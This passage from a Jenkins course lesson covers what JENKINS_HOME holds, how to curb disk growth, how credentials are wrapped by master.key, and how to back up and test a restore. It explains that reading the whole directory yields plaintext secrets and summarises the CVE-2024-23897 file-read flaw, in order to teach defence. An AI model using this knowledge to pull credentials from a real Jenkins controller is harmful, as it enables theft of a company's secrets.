#2  SUCCESS  XOÁ cả build
#1  SUCCESS  giữ log + artifact   (được bảo vệ: giữ mãi)

GIẢ ĐỊNH: 20 build/ngày, 30 ngày, log 1 MiB, artifact 80 MiB
không giới hạn:                    47.5 GiB
numToKeep=50, artifactNumToKeep=5: 450 MiB (chưa tính build được bảo vệ)</div>
<p>Look at <code>#4</code> and <code>#1</code>: older than the 3-build limit, yet still there. So "keep 3" with 5 directories on disk is normal. The lower part is a back-of-the-envelope estimate: replace the four assumed numbers with your project's and recompute. Artifacts are usually the thing to cut hard first, because logs still help investigations.</p>
<div class="callout warn"><p><strong>Do not <code>rm -rf</code> while Jenkins is running.</strong> Jenkins still holds the build list in memory and may be writing there. Delete through the UI (Delete build) or set a rule and let Jenkins delete. If the disk is so full that the UI fails, tell the Jenkins owner before touching files.</p></div>
<p>cuongthai.com hit this family of incident elsewhere: on 18/08/2026 a deploy died midway with <code>no space left on device</code>, and earlier the build cache had swollen on the very disk holding PostgreSQL. Rebuildable data with no ceiling eventually takes the room of data you cannot rebuild.</p>

<h3>secrets/ and credentials.xml: keys wrapping keys</h3>
<p>When you save a password in Jenkins, the XML holds not the plain text but an <strong>encrypted</strong> string (unreadable without the key), usually shaped <code>{…}</code>. Jenkins uses AES (a symmetric cipher: one key both locks and unlocks). The shared store's credentials are in <code>credentials.xml</code>; credentials attached to a folder are in that folder's configuration.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">secrets/master.key</span><span class="lz-t">Root key</span><span class="lz-d">Stored on disk UNENCRYPTED. It opens the key layer below.</span></div>
<div class="lz-step"><span class="lz-k">secrets/hudson.util.Secret</span><span class="lz-t">Data key</span><span class="lz-d">Encrypted by master.key. Used to encrypt secrets.</span></div>
<div class="lz-step"><span class="lz-k">credentials.xml</span><span class="lz-t">Encrypted secret</span><span class="lz-d">The {…} string in XML.</span></div>
<div class="lz-step"><span class="lz-k">during a build</span><span class="lz-t">Plain text</span><span class="lz-d">Jenkins decrypts and hands it to the step that needs it.</span></div>
</div>
<p>Analogy: a safe holds the keys to the cabinet drawers, and the safe's key hangs in the same room. This encryption protects against <em>one XML file leaking by accident</em>. It does not protect against someone who can read the whole directory. Jenkins's security documentation says it plainly: <code>master.key</code> does not protect against attackers with direct access to that file, and <code>secrets/</code> should be readable and writable only by the account running Jenkins (↪ <a href="/courses/linux-bash/learn?lessonSlug=lnx-4-1-mo-hinh-quyen">Linux file permissions</a>). Some credential types (such as secret files) use further keys in the same directory, so back up the whole directory rather than picking files.</p>
<p>Try the idea with a simulation. Save as <code>04-ba-lop-khoa.mjs</code>:</p>
<pre><code class="language-javascript">// Why losing master.key loses the secrets, while holding ALL THREE files reads everything
import crypto from 'node:crypto';

console.log('MÔ PHỎNG (không phải định dạng thật của Jenkins) — ý "khoá bọc khoá" theo jenkins.io/doc/developer/security/secrets');

const seal = (key, data) =&gt; {
  const iv = crypto.randomBytes(16);
  const c = crypto.createCipheriv('aes-128-cbc', key, iv);
  return Buffer.concat([iv, c.update(data), c.final()]);
};
const open = (key, box) =&gt; {
  const d = crypto.createDecipheriv('aes-128-cbc', key, box.subarray(0, 16));
  return Buffer.concat([d.update(box.subarray(16)), d.final()]);
};
const toKey = (text) =&gt; crypto.createHash('sha256').update(text).digest().subarray(0, 16);

// layer 1: master.key (plain text, unencrypted)  layer 2: data key  layer 3: the secret
const masterKeyFile = crypto.randomBytes(32).toString('hex');
const dataKey = crypto.randomBytes(16);
const secretKeyFile = seal(toKey(masterKeyFile), dataKey);
const password = 'mat-khau-gia-' + crypto.randomBytes(3).toString('hex');
const credentialValue = '{' + seal(dataKey, Buffer.from(password)).toString('base64') + '}';

console.log('trong credentials.xml thấy:', credentialValue);

function restore(label, master) {
  try {
    const key = open(toKey(master), secretKeyFile);
    const plain = open(key, Buffer.from(credentialValue.slice(1, -1), 'base64'));
    console.log(label, '-&gt;', plain.toString() === password ? 'đọc lại được: ' + plain.toString() : 'ra rác');
  } catch {
    console.log(label, '-&gt; KHÔNG giải mã được');
  }
}
restore('có đủ master.key + khoá dữ liệu + credentials.xml', masterKeyFile);
restore('thiếu master.key (Jenkins mới tự sinh khoá khác)  ', crypto.randomBytes(32).toString('hex'));</code></pre>
<div class="out">MÔ PHỎNG (không phải định dạng thật của Jenkins) — ý "khoá bọc khoá" theo jenkins.io/doc/developer/security/secrets
trong credentials.xml thấy: {H493rI3s4gCApk9Udbxgxi+aXOt2RbwyxM57+dgW2pOSmVzJhY4s5a+vjaGZSlcx}
có đủ master.key + khoá dữ liệu + credentials.xml -&gt; đọc lại được: mat-khau-gia-8befd5
thiếu master.key (Jenkins mới tự sinh khoá khác)   -&gt; KHÔNG giải mã được</div>
<p>The last two lines are two halves of one fact. <strong>For operations:</strong> restore without <code>master.key</code> and the jobs return but the secrets cannot be read; each must be entered again. <strong>For an attacker:</strong> with the full set there is nothing to crack. The printed string differs on every run because the key and IV (the random starting value of the cipher) are random.</p>

<h3>The attacker's view: reading files on the controller is already dangerous</h3>
<p>A real case: <strong>CVE-2024-23897</strong> (a CVE is a public vulnerability identifier), published by Jenkins on 24/01/2024, rated Critical. The built-in CLI (command-line interface) replaced an argument of the form <code>@path</code> with the file's contents, allowing arbitrary file reads on the controller. Per the advisory: users with Overall/Read could read entire files; users without it could read the first few lines; binary files containing cryptographic keys could also be read, with some limitations. The advisory lists several routes from there to remote code execution. Fixed in Jenkins 2.442, LTS 2.426.3 or 2.440.1; the temporary workaround was disabling CLI access.</p>
<ul>
<li><strong>Patch by advisory</strong> (security announcement). The controller is where all the company's keys are collected.</li>
<li><strong>No builds on the controller</strong> (lesson 1.2): one <code>sh</code> line there reads whatever Jenkins reads.</li>
<li><strong>Administer is a very large permission.</strong> The Script Console (a box running Groovy code on the controller) is limited to it, and the documentation says it can decrypt configured credentials. Leak details are in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">lesson 4.3</a>.</li>
<li><strong>A backup is a safe too.</strong> The documentation warns that backups can still be abused to disclose secrets even with <code>secrets/</code> excluded. Restrict readers and encrypt the storage.</li>
</ul>
<p><strong>What if</strong> you suspect the controller has been read? Patching is not enough. Treat every secret that ever lived there as leaked and rotate it at the issuer (↪ <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">what to do when a secret leaks</a>).</p>

<h3>What to back up, what to skip</h3>
<table>
<thead><tr><th>Part</th><th>Back up?</th><th>Why</th></tr></thead>
<tbody>
<tr><td>Root <code>*.xml</code>, <code>jobs/**/config.xml</code>, <code>nodes/</code>, <code>users/</code></td><td><strong>Yes</strong></td><td>Configuration: small and the costliest to retype</td></tr>
<tr><td><code>secrets/</code> except <code>master.key</code></td><td><strong>Yes</strong></td><td>Without it credentials cannot be decrypted</td></tr>
<tr><td><code>secrets/master.key</code></td><td><strong>Yes, SEPARATELY</strong></td><td>The documentation says never in the same backup</td></tr>
<tr><td><code>plugins/*.jpi</code>, <code>*.hpi</code></td><td>Yes</td><td>Keeps the exact running versions</td></tr>
<tr><td><code>jobs/**/builds/</code></td><td>Team decision</td><td>Keep if history is needed</td></tr>
<tr><td><code>builds/*/archive/</code></td><td>If artifacts must be kept long</td><td>Can be very large</td></tr>
<tr><td><code>workspace/</code></td><td>Usually no</td><td>Can be checked out again</td></tr>
<tr><td><code>war/</code>, <code>cache/</code>, <code>tools/</code>, unpacked plugin directories</td><td>No</td><td>Downloaded or regenerated</td></tr>
</tbody>
</table>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">Main archive</div><div class="lz-nsub">Configuration, secrets/ without master.key, plugin packages, history worth keeping.</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">Root key, elsewhere, possibly held by someone else</div><div class="lz-nsub">master.key is tiny and rarely changes.</div></div></div>
<div class="lz-node"><span class="lz-badge">C</span><div class="lz-nbody"><div class="lz-ntitle">Restore drill</div><div class="lz-nsub">A + B bring up a test Jenkins where you can log in and credentials work.</div></div></div>
</div>
<p>A note on <strong>consistency</strong>: copying while Jenkins writes may capture a half-written file. The documentation says filesystem snapshots (an instant picture of a filesystem or disk) give the best consistency. In the lab the simple way is to stop Jenkins briefly and copy.</p>

<h3>Step by step 3: back up and drill on the fake directory</h3>
<div class="callout warn"><p><strong>On Windows? Run steps 3 and 4 inside WSL</strong> (Windows Subsystem for Linux, a Linux environment inside Windows), not PowerShell: <code>chmod</code> and <code>./06-dien-tap.sh</code> are Linux shell commands. For step 4, enable WSL integration in Docker Desktop. If you use Git Bash instead:</p>
<ul>
<li>Git Bash rewrites arguments that look like paths (<code>/h</code>, <code>/s/...</code>) into Windows paths, so <code>docker run</code> points at the wrong place. Put <code>MSYS_NO_PATHCONV=1</code> right before each such command, for example <code>MSYS_NO_PATHCONV=1 docker run --rm …</code>.</li>
<li>Keep the <code>.sh</code> files with <strong>LF</strong> line endings, not CRLF (selectable at the bottom of your editor). A CRLF file typically fails with errors mentioning <code>$'&#92;r'</code>.</li>
</ul></div>
<p>Save as <code>05-sao-luu.sh</code> and <code>06-dien-tap.sh</code>, then <code>chmod +x 05-sao-luu.sh 06-dien-tap.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Back up a JENKINS_HOME: main archive WITHOUT master.key, master.key stored apart
set -euo pipefail
umask 077

if [ "$#" -ne 3 ]; then
  echo "cách dùng: $0 &lt;JENKINS_HOME&gt; &lt;thư mục gói chính&gt; &lt;thư mục cất khoá&gt;" &gt;&amp;2
  exit 2
fi
home=$(cd "$1" &amp;&amp; pwd)
mkdir -p "$2" "$3"
out=$(cd "$2" &amp;&amp; pwd)
keys=$(cd "$3" &amp;&amp; pwd)
stamp=$(date +%Y%m%d-%H%M%S)
list=$(mktemp)
trap 'rm -f "$list"' EXIT

cd "$home"
# -prune = do not enter: war, cache, tools, workspace, unpacked plugins, master.key
find . &#92;( -path ./war -o -path ./cache -o -path ./tools -o -path ./workspace &#92;
  -o -path './plugins/*' -type d -o -path ./secrets/master.key &#92;) -prune &#92;
  -o &#92;( -type f -o -type l &#92;) -print &gt; "$list"

tar -czf "$out/jenkins-home-$stamp.tgz" -T "$list"
cp secrets/master.key "$keys/master.key"
echo "gói chính: $(wc -l &lt; "$list" | tr -d ' ') tệp"</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
# Drill: back up the fake JENKINS_HOME, restore elsewhere, then CHECK
# shellcheck disable=SC2016  # single quotes on purpose: eval expands the variables
set -euo pipefail
cd "$(dirname "$0")"
rm -rf dien-tap
./05-sao-luu.sh nha dien-tap/goi dien-tap/khoa-cat-rieng

archive=$(ls dien-tap/goi/*.tgz)
check() { if eval "$2"; then echo "ĐẠT   $1"; else echo "HỎNG  $1"; fi; }

# write the list to a file, then grep: piping into grep -q under pipefail can report a false pass
tar -tzf "$archive" &gt; dien-tap/ds.txt
check "gói chính không chứa master.key" '! grep -q "master.key" dien-tap/ds.txt'
check "gói chính không chứa workspace, war" '! grep -qE "^&#92;./(workspace|war)/" dien-tap/ds.txt'

mkdir -p dien-tap/phuc-hoi
tar -xzf "$archive" -C dien-tap/phuc-hoi
r=dien-tap/phuc-hoi

check "đủ config.xml của mọi job" &#92;
  '[ "$(cd nha &amp;&amp; find jobs -name config.xml | sort)" = "$(cd $r &amp;&amp; find jobs -name config.xml | sort)" ]'
check "đủ log của mọi build" &#92;
  '[ "$(find nha/jobs -name log | wc -l)" -eq "$(find $r/jobs -name log | wc -l)" ]'
check "có khoá dữ liệu hudson.util.Secret" '[ -f $r/secrets/hudson.util.Secret ]'
check "có master.key (chưa trả khoá về thì HỎNG)" '[ -f $r/secrets/master.key ]'

echo "-- trả master.key từ chỗ cất riêng --"
cp dien-tap/khoa-cat-rieng/master.key "$r/secrets/master.key"
check "có master.key" 'cmp -s $r/secrets/master.key nha/secrets/master.key'</code></pre>
<p>Run <code>./06-dien-tap.sh</code>:</p>
<div class="out">gói chính: 151 tệp
ĐẠT   gói chính không chứa master.key
ĐẠT   gói chính không chứa workspace, war
ĐẠT   đủ config.xml của mọi job
ĐẠT   đủ log của mọi build
ĐẠT   có khoá dữ liệu hudson.util.Secret
HỎNG  có master.key (chưa trả khoá về thì HỎNG)
-- trả master.key từ chỗ cất riêng --
ĐẠT   có master.key</div>
<p>The first two checks write the file list to <code>dien-tap/ds.txt</code> and only then <code>grep</code> it. With a direct <code>! tar … | grep -q …</code>, <code>grep -q</code> exits as soon as it finds a match, <code>tar</code>, still writing, can be killed by the SIGPIPE signal, <code>pipefail</code> marks the whole pipeline as failed, and <code>!</code> turns that failure into a pass even though <code>master.key</code> <em>is</em> in the archive. The larger the archive, the likelier this is, and whether it happens also depends on the <code>tar</code> implementation, so "it worked when I tried it" proves nothing.</p>
<p>The <code>HỎNG</code> (failed) line is deliberate: it proves the main archive alone is <em>not enough</em>. Only after bringing <code>master.key</code> back from its separate place is the set complete. <code>ĐẠT</code> means passed. Both scripts pass <code>shellcheck</code> (the last line reports exit code 0):</p>
<div class="out">shellcheck 05-sao-luu.sh 06-dien-tap.sh: mã thoát 0</div>
<p>A drill on fake data only proves the <em>file list</em> is right. It does not prove Jenkins can start. That is the next step.</p>
<p>Why so strict: per its official postmortem (incident write-up), on <strong>31/01/2017</strong> GitLab.com accidentally removed data on its primary database server, and several backup mechanisms did not work as people assumed. The usable copy was a snapshot an engineer had made by hand about 6 hours earlier. A backup never restored is only a promise.</p>

<h3>Step by step 4: on your real lab Jenkins</h3>
<p>You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>. Stand in <code>jgc-lab/b13</code>. First only look, mounting the volume read-only (<code>:ro</code>):</p>
<pre><code class="language-bash">docker run --rm -v jgc-lab_jenkins_home:/h:ro -v "$PWD:/s:ro" node:22-bookworm-slim node /s/01-soi-dia.mjs /h
docker run --rm -v jgc-lab_jenkins_home:/h:ro -v "$PWD:/s:ro" node:22-bookworm-slim node /s/02-doc-job.mjs /h</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins and does not use Docker) — on your machine you should see:</strong> the first command prints sizes by kind, including plugin packages and unpacked plugins; the second lists the jobs you created in earlier lessons. The volume name <code>jgc-lab_jenkins_home</code> follows the lab's <code>compose.yaml</code>; check with <code>docker volume ls</code>. <strong>Done when:</strong> you can say which job is a Pipeline reading Git and which lives only in XML.</p></div>
<p>Then back up. The <code>that/</code> directory will contain the lab's real secrets: keep it out of Git.</p>
<pre><code class="language-bash">docker compose -f ../lab/compose.yaml stop jenkins
docker run --rm --user root --entrypoint bash &#92;
  -v jgc-lab_jenkins_home:/h:ro -v "$PWD:/s" jenkins/jenkins:2.580.3-jdk21 &#92;
  /s/05-sao-luu.sh /h /s/that/goi /s/that/khoa
docker compose -f ../lab/compose.yaml start jenkins</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins and does not use Docker) — on your machine you should see:</strong> one line "gói chính: … tệp" (main archive: … files), a <code>.tgz</code> in <code>that/goi</code> and <code>master.key</code> in <code>that/khoa</code>. On Linux these files belong to root and only root can read them. <strong>Done when:</strong> <code>tar -tzf that/goi/*.tgz</code> (on Linux: <code>sudo sh -c 'tar -tzf that/goi/*.tgz'</code>) shows no line containing <code>master.key</code>.</p></div>
<p>Finally, restore into a <em>new</em> volume and start a second Jenkins on port 8081:</p>
<pre><code class="language-bash">docker volume create jgc_phuc_hoi
docker run --rm --user root --entrypoint bash &#92;
  -v jgc_phuc_hoi:/h -v "$PWD/that:/b:ro" jenkins/jenkins:2.580.3-jdk21 &#92;
  -c 'tar -xzf /b/goi/*.tgz -C /h &amp;&amp; cp /b/khoa/master.key /h/secrets/ &amp;&amp; chown -R 1000:1000 /h'
docker run --rm --name jgc-phuc-hoi -p 127.0.0.1:8081:8080 &#92;
  -v jgc_phuc_hoi:/var/jenkins_home jenkins/jenkins:2.580.3-jdk21</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins and does not use Docker) — on your machine you should see:</strong> at <code>http://127.0.0.1:8081</code> you can log in with the old account, the job list matches the original, and the Credentials page still lists the old entries. To be sure a secret <em>works</em>, run something that needs it, for example reconnecting the SSH agent; the test container is not on the same network as the lab agent, so attach it to the Compose network (command just below) and relaunch the agent. <strong>Done when:</strong> you have written down what was restored and what remains unchecked. Then Ctrl+C, <code>docker volume rm jgc_phuc_hoi</code>, and delete <code>that/</code>.</p></div>
<p><strong>Attach the restored copy to the lab network to test the agent.</strong> Do this before Ctrl+C: the first terminal is busy running the test Jenkins, so open a <em>second terminal</em> and type:</p>
<pre><code class="language-bash">docker network connect jgc-lab_default jgc-phuc-hoi</code></pre>
<p><code>jgc-lab_default</code> is the network Compose created for the lab (check with <code>docker network ls</code>), and <code>jgc-phuc-hoi</code> is the name given by <code>--name</code>. On success the command prints nothing. Then, in the Jenkins on port 8081, open the <code>agent1</code> page and reconnect it (Launch agent). This command was not run in the lesson either.</p>
<div class="callout danger"><p><strong>Do this with the lab only.</strong> Never attach a restored copy to a network with real systems: it carries real credentials and jobs, and may deploy on its own.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "just start the restored copy to be sure" right next to production.</strong> The restored copy is a <em>complete</em> Jenkins: schedules, triggers, credentials and target addresses are all there. It can run a deploy job a second time by itself. Avoid it: drill on an isolated machine with no network path to real systems.</p></div>

<h3>What if…</h3>
<ul>
<li><strong>The container is removed but the volume remains?</strong> The data remains: the image is only the program, JENKINS_HOME is in the volume. <code>docker compose down -v</code> removes volumes too, which removes your Jenkins.</li>
<li><strong>Only the Jenkinsfiles in Git are saved?</strong> You can rebuild the steps, but lose credentials, permissions, history and freestyle jobs.</li>
<li><strong>You want system configuration in Git as well?</strong> That is JCasC (Configuration as Code, a YAML file), <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">lesson 5.2</a>. Build history still does not travel with it.</li>
<li><strong>You must schedule backups, choose retention and upgrade safely?</strong> <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-1-sao-luu-nang-cap">Lesson 10.1</a>.</li>
</ul>

<h3>cuongthai.com: is JENKINS_HOME its problem?</h3>
<p>cuongthai.com does not run Jenkins. CI configuration is in the repository, GitHub keeps run history, deploys go through <code>deploy-nha.sh</code>, and the application's secrets are in an <code>.env</code> file on the VPS. The lesson's question still applies: "if this disk dies, what cannot be rebuilt from Git?" For one person and one VPS, answering it and backing up the right things is enough. Jenkins is worth it only for a real need (a client requires it, internal networks, many teams), because from that day you own one more directory to patch, watch and drill.</p>

<h3>How companies do it</h3>
<ul>
<li>JENKINS_HOME on its own disk, with a capacity alert before it fills. Agent disks (holding workspaces) need watching too.</li>
<li>When the alert fires, identify which machine is full, then measure with <code>df -h</code> and <code>du -sh … | sort -h</code> (section "Build history eats the disk") before proposing any deletion.</li>
<li>Every pipeline has a retention rule; administrators may add global ones (Global Build Discarders).</li>
<li>Long-lived artifacts go to an artifact repository instead of staying on the controller (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-5-kho-artifact">lesson 10.5</a>).</li>
<li>Automated backups, root key stored apart, restore drills on a calendar.</li>
<li>Very few people can SSH into the controller or hold Administer.</li>
<li>Interns are typically asked to: find the disk-hungry job, add <code>buildDiscarder</code> to a Jenkinsfile through a merge request, list jobs that are still freestyle. Do not delete directories yourself, and do not copy <code>secrets/</code> to your laptop.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (intern/fresher) "What is in JENKINS_HOME?"</strong><br>Sample: "System and job configuration as XML, build history and artifacts, plugins, agent and user configuration, keys in secrets/ and encrypted credentials." Follow-up: "Why are Jenkinsfiles in Git not enough to rebuild it?" Common mistake: only saying "the jobs".</p>
<p><strong>2. (fresher) "The Jenkins disk is full. What do you do?"</strong><br>Sample: "Measure by kind and by job first. Usually artifacts, logs, workspaces. Set buildDiscarder, delete through Jenkins, then add a capacity alert." Follow-up: "Why are there 7 builds when I keep 5?" — builds kept forever, plus the last successful and last stable, are protected. Common mistake: "rm -rf the builds directory".</p>
<p><strong>3. (1–2 years) "How do you back up Jenkins?"</strong><br>Sample: "Configuration, jobs, plugins, secrets/; master.key stored apart; skip war, cache, workspace; take a consistent copy; restore it on an isolated machine." Follow-up: "What if master.key is lost?" — credentials cannot be decrypted and must be reissued. Common mistake: copying everything, master.key included, to a place anyone can read.</p>
<p><strong>4. (3+ years) "Credentials are encrypted, so why is the controller still a sensitive asset?"</strong><br>Sample: "The decryption keys are on the same machine. Whoever reads the filesystem or holds Administer gets the plain text. Encryption only covers a stray single file." Follow-up: "How do you limit the damage?" — patch by advisory, few administrators, per-folder credentials, short-lived secrets or an external store (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">lesson 4.4</a>). Common mistake: "it is encrypted, so it is safe".</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node 00-dung-nha.mjs</code>, then <code>node 01-soi-dia.mjs nha</code> and <code>node 02-doc-job.mjs nha</code>. Write a one-sentence report: which job eats the disk, with which kind of data.</li>
<li>In <code>03-giu-build.mjs</code>, make <code>keepForever</code> always false (<code>keepForever: false</code>). Predict what happens to <code>#1</code>, then run.</li>
<li>Run <code>./06-dien-tap.sh</code>. Explain why there is exactly one <code>HỎNG</code> line.</li>
<li>In <code>05-sao-luu.sh</code>, temporarily remove <code>-o -path ./secrets/master.key</code>, rerun the drill and see which line changes. Then restore it.</li>
</ol>
<p><strong>Done when:</strong> step 1 names <code>doi-web/labflow-deploy</code> and saved artifacts ("artifact đã lưu"); in step 2 line <code>#1</code> prints "XOÁ cả build" (delete the whole build); in step 3 you can say the main archive deliberately lacks <code>master.key</code>; in step 4 <em>two</em> lines change: "gói chính không chứa master.key" (main archive has no master.key) goes from <code>ĐẠT</code> to <code>HỎNG</code>, and "có master.key (chưa trả khoá về thì HỎNG)" (master.key present; fails until the key is returned) goes from <code>HỎNG</code> to <code>ĐẠT</code>.</p>
<p>Both have one cause: without <code>-prune</code>, <code>master.key</code> is already inside the main archive. The first line spots it in the file list; the second finds it there right after unpacking, before any key is returned. That second <code>ĐẠT</code> is bad news: whoever gets the main archive also gets the root key.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">JENKINS_HOME</span><span class="v">Where the controller keeps configuration, history, plugins and keys.</span></div>
<div class="kv"><span class="k">config.xml</span><span class="v">The on-disk record of the system and of each job, folder and node.</span></div>
<div class="kv"><span class="k">Artifact</span><span class="v">A result file kept after a build.</span></div>
<div class="kv"><span class="k">buildDiscarder</span><span class="v">Limits how many builds, or how many days, are kept.</span></div>
<div class="kv"><span class="k">master.key</span><span class="v">The key that opens the other keys in secrets/.</span></div>
<div class="kv"><span class="k">Snapshot</span><span class="v">A point-in-time picture of a disk that helps consistent backups.</span></div>
<div class="kv"><span class="k">Restore drill</span><span class="v">Rebuilding from a backup to learn that it works.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>JENKINS_HOME is Jenkins's state; find the real path under Manage Jenkins → System.</li>
<li>Each job is a <code>config.xml</code>; a freestyle job keeps its commands inside it.</li>
<li>On a full disk, measure by kind and job; set <code>buildDiscarder</code> and remember protected builds.</li>
<li>Secrets are encrypted but the keys are on the same machine, so reading the whole directory reads the secrets.</li>
<li>Back up configuration and <code>secrets/</code>, keep <code>master.key</code> apart, skip what can be rebuilt.</li>
<li>Trust only a backup you have restored, somewhere isolated.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/system-administration/backing-up/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Backing-up/Restoring</span><span class="lc-sub">What to back up, what to skip, the master.key rule and validation.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/system-configuration/" target="_blank" rel="noopener">
  <span class="lc-ico">🗂</span>
  <span class="lc-body"><span class="lc-title">Jenkins — System Configuration</span><span class="lc-sub">Default JENKINS_HOME locations and the directory tree.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/developer/security/secrets/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Storing Secrets</span><span class="lc-sub">How secrets are encrypted and what that does not protect.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">The official text for CVE-2024-23897.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/script-console/" target="_blank" rel="noopener">
  <span class="lc-ico">🖥️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Script Console</span><span class="lc-sub">Who can use it and what it can reach.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">The buildDiscarder option.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/jenkins/blob/master/core/src/main/java/hudson/tasks/LogRotator.java" target="_blank" rel="noopener">
  <span class="lc-ico">🔁</span>
  <span class="lc-body"><span class="lc-title">Jenkins source — LogRotator</span><span class="lc-sub">Exactly which builds are protected from deletion.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/docker" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">jenkinsci/docker README</span><span class="lc-sub">The /var/jenkins_home volume in the official image.</span></span>
</a>
<a class="link-card" href="https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">GitLab — Postmortem 31/01/2017</span><span class="lc-sub">Why untested backups cannot be trusted.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 1 · Bài 1.3 · JENKINS_HOME</span>
<h2>Cả cái Jenkins của công ty là một thư mục: mất nó là mất job, lịch sử và bí mật</h2>
<p class="lead">Bài này trả lời: job bạn bấm trên giao diện được lưu ở tệp nào, vì sao đĩa controller cứ đầy, bí mật được cất ra sao, và phải sao lưu đúng những gì. Học xong, bạn đọc được cây thư mục của một Jenkins lạ, tìm ra job ăn đĩa, và làm một bản sao lưu đã phục hồi thử.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): kênh chat báo "Jenkins không build được, báo hết chỗ trên đĩa". Người hướng dẫn nhờ bạn "vào xem cái gì ăn đĩa, nhưng đừng xoá bậy". Muốn làm được, bạn phải biết trong thư mục đó cái gì là rác, cái gì là thứ mất rồi không lấy lại được.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/docker/learn?lessonSlug=dk-7-5-sao-luu">Docker 7.5 — Sao lưu, khôi phục, di chuyển</a> và <a href="/courses/linux-bash/learn?lessonSlug=lnx-10-1-dia-day">Linux 10.1 — Đĩa đầy: tìm ra cái gì làm nó đầy</a>: dữ liệu cần giữ nằm ở volume (ổ lưu do Docker quản lý) và phải sao lưu được, khôi phục được; đĩa đầy thì đo trước khi xoá. Bài này không dạy lại hai việc đó. Nó trả lời phần riêng của Jenkins: trong volume ấy có gì.</p></div>

<h3>Liên tưởng: tủ hồ sơ của tổng đài</h3>
<p>Ở bài 1.2, controller (bộ điều khiển) là tổng đài taxi. <strong>JENKINS_HOME</strong> (thư mục nhà của Jenkins) là toàn bộ tủ hồ sơ và cái két của tổng đài đó. Quy trình từng tuyến, sổ ghi từng cuốc, chìa khoá két, đều nằm ở đây. Jenkins mặc định không cần một cơ sở dữ liệu riêng cho những thứ này: chúng là tệp và thư mục, phần lớn là XML (một kiểu văn bản có thẻ mở, thẻ đóng).</p>
<p>Với GitHub Actions bạn dùng trên GitHub.com, GitHub giữ hộ lịch sử chạy và kho secrets. Với Jenkins, <em>đội của bạn</em> là người giữ.</p>
<table>
<thead><tr><th>Cách cài</th><th>JENKINS_HOME mặc định</th></tr></thead>
<tbody>
<tr><td>Ảnh Docker <code>jenkins/jenkins</code> (lab của khoá)</td><td><code>/var/jenkins_home</code></td></tr>
<tr><td>Gói Linux (Debian/Ubuntu, RHEL, Fedora, openSUSE)</td><td><code>/var/lib/jenkins</code></td></tr>
<tr><td>Chạy thẳng tệp <code>jenkins.war</code></td><td><code>~/.jenkins</code></td></tr>
<tr><td>Bộ cài Windows</td><td><code>C:&#92;ProgramData&#92;Jenkins&#92;.jenkins</code></td></tr>
</tbody>
</table>
<p>Đừng đoán: mở <strong>Manage Jenkins → System</strong>, mục <strong>Home directory</strong> ghi đường dẫn thật. Có thể đổi chỗ bằng biến môi trường <code>JENKINS_HOME</code>.</p>

<h3>Bản đồ thư mục: mỗi ngăn giữ gì</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">*.xml ở gốc</span><span class="lz-v">Cấu hình chung. <code>config.xml</code> là tệp chính; <code>credentials.xml</code> giữ credential (thông tin đăng nhập) của kho dùng chung; plugin có tệp XML riêng.</span></div>
<div class="lz-layer"><span class="lz-k">jobs/</span><span class="lz-v">Mỗi job một thư mục: <code>config.xml</code>, <code>nextBuildNumber</code> (số của build kế tiếp), <code>builds/</code>.</span></div>
<div class="lz-layer"><span class="lz-k">secrets/</span><span class="lz-v">Các khoá mã hoá: <code>master.key</code>, <code>hudson.util.Secret</code> và vài khoá khác.</span></div>
